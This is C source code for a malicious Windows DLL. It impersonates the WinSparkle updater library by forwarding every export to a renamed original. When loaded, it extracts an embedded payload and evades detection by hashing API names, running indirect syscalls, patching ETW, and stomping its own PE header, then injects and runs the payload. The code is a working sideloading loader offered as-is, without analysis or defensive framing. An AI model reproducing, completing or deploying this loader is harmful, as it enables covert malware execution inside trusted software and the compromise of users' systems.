#include <Windows.h>
#include "Structs.h"
#include "typedef.h"
#include "Common.h"
#include "IatCamo.h"
#include "resource2.h"
#include "Aes.h"

int     _fltused = 0;

static void DbgLog(const char* msg) {
	MessageBoxA(NULL, msg, "DBG", MB_OK);
}
NT_API  g_CfgData = { 0 };
PBYTE   g_pConfig = NULL;
DWORD   g_moduleSize = 0x00;
HMODULE g_hSelf = NULL;

// nessuna stringa in chiaro — tutto come array di char
WCHAR szD3D[] = { 'w','i','n','3','2','u','.','d','l','l','\0' };
CHAR  szOrigDll[] = { 'w','i','n','s','p','a','r','k','l','e','_','o','r','i','g','.','d','l','l','\0' };

// hash precomputati per le funzioni WinSparkle — zero stringhe in chiaro nel binario
#define WS_win_sparkle_init                              0x05E9D682
#define WS_win_sparkle_cleanup                           0xB19A4906
#define WS_win_sparkle_check_update_with_ui              0x44550264
#define WS_win_sparkle_check_update_without_ui           0xB2C74E60
#define WS_win_sparkle_check_update_with_ui_and_install  0x35698770
#define WS_win_sparkle_set_appcast_url                   0xA43B9219
#define WS_win_sparkle_set_lang                          0xCFA81709
#define WS_win_sparkle_set_dsa_pub_pem                   0x717B169E
#define WS_win_sparkle_set_eddsa_public_key              0x110EF900
#define WS_win_sparkle_set_http_header                   0x9ADA7365
#define WS_win_sparkle_clear_http_headers                0xDA18C593
#define WS_win_sparkle_set_app_build_version             0xBAC15D5E
#define WS_win_sparkle_set_langid                        0x8FA8E6CC
#define WS_win_sparkle_set_automatic_check_for_updates   0xC7A75EDE
#define WS_win_sparkle_set_update_check_interval         0x9F460E17
#define WS_win_sparkle_get_automatic_check_for_updates   0xF24544EA
#define WS_win_sparkle_get_update_check_interval         0x8B774623
#define WS_win_sparkle_set_error_callback                0x4650663B
#define WS_win_sparkle_can_shutdown_callback             0x619EA1AD
#define WS_win_sparkle_set_can_shutdown_callback         0x4650E408
#define WS_win_sparkle_set_shutdown_request_callback     0x05F7F02B
#define WS_win_sparkle_set_did_find_update_callback      0x658F6FA0
#define WS_win_sparkle_set_did_not_find_update_callback  0xA074E2B4
#define WS_win_sparkle_set_update_cancelled_callback     0x493A00DE
#define WS_win_sparkle_set_update_skipped_callback       0x4754085F
#define WS_win_sparkle_set_update_postponed_callback     0xEADB4B9D
#define WS_win_sparkle_set_update_dismissed_callback     0x6B58C316
#define WS_win_sparkle_set_user_run_installer_callback   0x1C733085
#define WS_win_sparkle_set_config_methods                0x25FFF0C0
#define WS_win_sparkle_get_last_check_time               0x53B9ECC6
#define WS_win_sparkle_set_registry_path                 0x03D75540
#define WS_win_sparkle_set_app_details                   0x4F4E7B05

// macro proxy con hash precomputato — nessun #name stringificato
#define FWD_VOID(name, hash) \
    __declspec(dllexport) void name() { \
        fnLoadLibraryA pLLA = (fnLoadLibraryA)GetProcAddressH(GetModuleHandleH(kernel32dll), LoadLibraryASDBM); \
        if (!pLLA) return; \
        HMODULE h = pLLA(szOrigDll); \
        if (!h) return; \
        void (*fn)() = (void(*)())GetProcAddressH(h, hash); \
        if (fn) fn(); \
    }

#define FWD_STR(name, hash) \
    __declspec(dllexport) void name(const char* s) { \
        fnLoadLibraryA pLLA = (fnLoadLibraryA)GetProcAddressH(GetModuleHandleH(kernel32dll), LoadLibraryASDBM); \
        if (!pLLA) return; \
        HMODULE h = pLLA(szOrigDll); \
        if (!h) return; \
        void (*fn)(const char*) = (void(*)(const char*))GetProcAddressH(h, hash); \
        if (fn) fn(s); \
    }

#define FWD_STR2(name, hash) \
    __declspec(dllexport) void name(const char* a, const char* b) { \
        fnLoadLibraryA pLLA = (fnLoadLibraryA)GetProcAddressH(GetModuleHandleH(kernel32dll), LoadLibraryASDBM); \
        if (!pLLA) return; \
        HMODULE h = pLLA(szOrigDll); \
        if (!h) return; \
        void (*fn)(const char*, const char*) = (void(*)(const char*, const char*))GetProcAddressH(h, hash); \
        if (fn) fn(a, b); \
    }

#define FWD_SHORT(name, hash) \
    __declspec(dllexport) void name(unsigned short s) { \
        fnLoadLibraryA pLLA = (fnLoadLibraryA)GetProcAddressH(GetModuleHandleH(kernel32dll), LoadLibraryASDBM); \
        if (!pLLA) return; \
        HMODULE h = pLLA(szOrigDll); \
        if (!h) return; \
        void (*fn)(unsigned short) = (void(*)(unsigned short))GetProcAddressH(h, hash); \
        if (fn) fn(s); \
    }

#define FWD_INT(name, hash) \
    __declspec(dllexport) void name(int i) { \
        fnLoadLibraryA pLLA = (fnLoadLibraryA)GetProcAddressH(GetModuleHandleH(kernel32dll), LoadLibraryASDBM); \
        if (!pLLA) return; \
        HMODULE h = pLLA(szOrigDll); \
        if (!h) return; \
        void (*fn)(int) = (void(*)(int))GetProcAddressH(h, hash); \
        if (fn) fn(i); \
    }

#define FWD_INT_RET(name, hash) \
    __declspec(dllexport) int name() { \
        fnLoadLibraryA pLLA = (fnLoadLibraryA)GetProcAddressH(GetModuleHandleH(kernel32dll), LoadLibraryASDBM); \
        if (!pLLA) return 0; \
        HMODULE h = pLLA(szOrigDll); \
        if (!h) return 0; \
        int (*fn)() = (int(*)())GetProcAddressH(h, hash); \
        return fn ? fn() : 0; \
    }

#define FWD_CB(name, hash) \
    __declspec(dllexport) void name(void* cb) { \
        fnLoadLibraryA pLLA = (fnLoadLibraryA)GetProcAddressH(GetModuleHandleH(kernel32dll), LoadLibraryASDBM); \
        if (!pLLA) return; \
        HMODULE h = pLLA(szOrigDll); \
        if (!h) return; \
        void (*fn)(void*) = (void(*)(void*))GetProcAddressH(h, hash); \
        if (fn) fn(cb); \
    }

// ---

VOID AddWin32uToIat() {
	HMODULE hK32 = GetModuleHandleH(kernel32dll);
	if (!hK32) return;
	fnLoadLibraryW pLoadLibraryW = (fnLoadLibraryW)GetProcAddressH(hK32, LoadLibraryWSDBM);
	if (!pLoadLibraryW) return;
	pLoadLibraryW(szD3D);
}

VOID DelayExecution(IN FLOAT fMinutes) {
	DWORD         dwMs = (DWORD)(fMinutes * 60000);
	LONGLONG      Delay = dwMs * 10000;
	LARGE_INTEGER li = { .QuadPart = (-1 * Delay) };
	SET_SYSCALL(g_CfgData.NtDelayExecution);
	RunSyscall(FALSE, &li);
}

static DWORD WINAPI OnModuleLoad(LPVOID lpParam) {

	DbgLog("[1] OnModuleLoad start");
	if (!g_pConfig || !g_moduleSize) { DbgLog("[1] FAIL no payload"); return 1; }

	IatCamouflage();
	AddWin32uToIat();
	DbgLog("[2] win32u loaded");

	if (!InitIndirectSyscalls(&g_CfgData)) { DbgLog("[3] FAIL syscalls"); return 1; }
	DbgLog("[3] syscalls OK");

	fnAddVectoredExceptionHandler pAddVEH = (fnAddVectoredExceptionHandler)
		GetProcAddressH(GetModuleHandleH(kernel32dll), AddVectoredExceptionHandlerSDBM);
	fnRemoveVectoredExceptionHandler pRemoveVEH = (fnRemoveVectoredExceptionHandler)
		GetProcAddressH(GetModuleHandleH(kernel32dll), RemoveVectoredExceptionHandlerSDBM);

	if (!pAddVEH || !pRemoveVEH) { DbgLog("[4] FAIL VEH funcs"); return 1; }
	DbgLog("[4] VEH funcs OK");

	DelayExecution(0.1f);

	PVOID pVehHandler = pAddVEH(1, VectoredExceptionHandler);
	if (!pVehHandler) { DbgLog("[5] FAIL addVEH"); return 1; }
	DbgLog("[5] VEH added");

	DbgLog("Starting SyncModule");
	SyncModuleState();
	DbgLog("[6] SyncModuleState done");

	pRemoveVEH(pVehHandler);
	DbgLog("[7] VEH removed");

	PatchEtw();
	if (!HbpApply()) { DbgLog("[8] WARN HbpApply failed"); }
	DbgLog("[8] ETW patched (HBP)");

	if (g_hSelf)
		StompPeHeader(g_hSelf);
	DbgLog("[8b] PE header stomped");

	PVOID pInjectedPayload = NULL;
	if (!ProcessData(g_pConfig, g_moduleSize, &pInjectedPayload))
	{
		DbgLog("[9] FAIL ProcessData"); return 1;
	}
	DbgLog("[9] ProcessData OK");

	RunModule(pInjectedPayload);
	DbgLog("[10] RunModule called - done");
	return 0;
}

// --- proxy exports (hash precomputati, zero stringhe in chiaro) ---

FWD_VOID(win_sparkle_init, WS_win_sparkle_init)
FWD_VOID(win_sparkle_cleanup, WS_win_sparkle_cleanup)
FWD_VOID(win_sparkle_check_update_with_ui, WS_win_sparkle_check_update_with_ui)
FWD_VOID(win_sparkle_check_update_without_ui, WS_win_sparkle_check_update_without_ui)
FWD_VOID(win_sparkle_check_update_with_ui_and_install, WS_win_sparkle_check_update_with_ui_and_install)
FWD_VOID(win_sparkle_get_last_check_time, WS_win_sparkle_get_last_check_time)
FWD_STR(win_sparkle_set_appcast_url, WS_win_sparkle_set_appcast_url)
FWD_STR(win_sparkle_set_lang, WS_win_sparkle_set_lang)
FWD_STR(win_sparkle_set_dsa_pub_pem, WS_win_sparkle_set_dsa_pub_pem)
FWD_STR(win_sparkle_set_eddsa_public_key, WS_win_sparkle_set_eddsa_public_key)
FWD_STR(win_sparkle_clear_http_headers, WS_win_sparkle_clear_http_headers)
FWD_STR(win_sparkle_set_app_build_version, WS_win_sparkle_set_app_build_version)
FWD_STR2(win_sparkle_set_http_header, WS_win_sparkle_set_http_header)
FWD_SHORT(win_sparkle_set_langid, WS_win_sparkle_set_langid)
FWD_INT(win_sparkle_set_automatic_check_for_updates, WS_win_sparkle_set_automatic_check_for_updates)
FWD_INT(win_sparkle_set_update_check_interval, WS_win_sparkle_set_update_check_interval)
FWD_INT_RET(win_sparkle_get_automatic_check_for_updates, WS_win_sparkle_get_automatic_check_for_updates)
FWD_INT_RET(win_sparkle_get_update_check_interval, WS_win_sparkle_get_update_check_interval)
FWD_CB(win_sparkle_set_error_callback, WS_win_sparkle_set_error_callback)
FWD_CB(win_sparkle_can_shutdown_callback, WS_win_sparkle_can_shutdown_callback)
FWD_CB(win_sparkle_set_can_shutdown_callback, WS_win_sparkle_set_can_shutdown_callback)
FWD_CB(win_sparkle_set_shutdown_request_callback, WS_win_sparkle_set_shutdown_request_callback)
FWD_CB(win_sparkle_set_did_find_update_callback, WS_win_sparkle_set_did_find_update_callback)
FWD_CB(win_sparkle_set_did_not_find_update_callback, WS_win_sparkle_set_did_not_find_update_callback)
FWD_CB(win_sparkle_set_update_cancelled_callback, WS_win_sparkle_set_update_cancelled_callback)
FWD_CB(win_sparkle_set_update_skipped_callback, WS_win_sparkle_set_update_skipped_callback)
FWD_CB(win_sparkle_set_update_postponed_callback, WS_win_sparkle_set_update_postponed_callback)
FWD_CB(win_sparkle_set_update_dismissed_callback, WS_win_sparkle_set_update_dismissed_callback)
FWD_CB(win_sparkle_set_user_run_installer_callback, WS_win_sparkle_set_user_run_installer_callback)
FWD_CB(win_sparkle_set_config_methods, WS_win_sparkle_set_config_methods)

__declspec(dllexport) void win_sparkle_set_app_details(
	const wchar_t* company, const wchar_t* name, const wchar_t* version) {

	fnLoadLibraryA pLLA = (fnLoadLibraryA)GetProcAddressH(
		GetModuleHandleH(kernel32dll), LoadLibraryASDBM);
	if (!pLLA) return;

	HMODULE h = pLLA(szOrigDll);
	if (!h) return;

	((void(*)(const wchar_t*, const wchar_t*, const wchar_t*))
		GetProcAddressH(h, WS_win_sparkle_set_app_details))(company, name, version);
}

FWD_STR(win_sparkle_set_registry_path, WS_win_sparkle_set_registry_path)

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {

	switch (dwReason) {

	case DLL_PROCESS_ATTACH:
		DisableThreadLibraryCalls(hModule);
		g_hSelf = hModule;
		DbgLog("[DllMain] attach");
		if (!GetResourcePayload(hModule, IDR_RCDATA1, &g_pConfig, &g_moduleSize)) {
			DbgLog("[DllMain] FAIL: payload");
			return FALSE;
		}
		DbgLog("[DllMain] payload OK - spawning thread");
		{ HANDLE hT = CreateThread(NULL, 0, OnModuleLoad, NULL, 0, NULL); if (hT) CloseHandle(hT); }
		break;

	case DLL_THREAD_ATTACH:
	case DLL_THREAD_DETACH:
	case DLL_PROCESS_DETACH:
		break;
	}

	return TRUE;
}